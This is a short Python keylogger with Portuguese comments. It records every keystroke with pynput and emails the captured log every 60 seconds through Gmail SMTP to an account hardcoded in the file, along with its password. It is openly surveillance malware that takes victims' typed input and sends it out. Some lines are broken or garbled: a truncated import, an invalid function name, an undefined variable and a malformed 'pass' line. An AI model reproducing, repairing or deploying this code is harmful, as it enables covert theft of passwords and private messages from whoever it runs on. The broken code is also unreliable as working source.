from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threa

#CONFIGURAÇÃO DE EMAIL
EMAIL_ORIGEM = "testekeylogger@gmail.com"
EMAIL_DESTINO = "testeleylogger@gmail.com"
SENHA_EMAIL = "cuscoverde123"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] =  "Dados do Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
           server = smtplib.SMTP('smtp.gmail.com', 587)
           server.starttls()
           server.login(EMAIL_ORIGEM, SENHA_EMAIL)
           server.send_message(msg)
           server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}")
        log = ""
        Timer(60, enviar_email).start()  # Envia email a cada 60 segundos
def on press(key):
    global log
    try:
        if key.char is not None:
            log += key.char
    except AttributeError:
        if key in IGNORAR:
            return

        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            log += f"[{key}]"
    else:
        pass = Ignorar contgrol, shift, alt, etc.

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()  # Inicia o envio de email
    listener.join()
    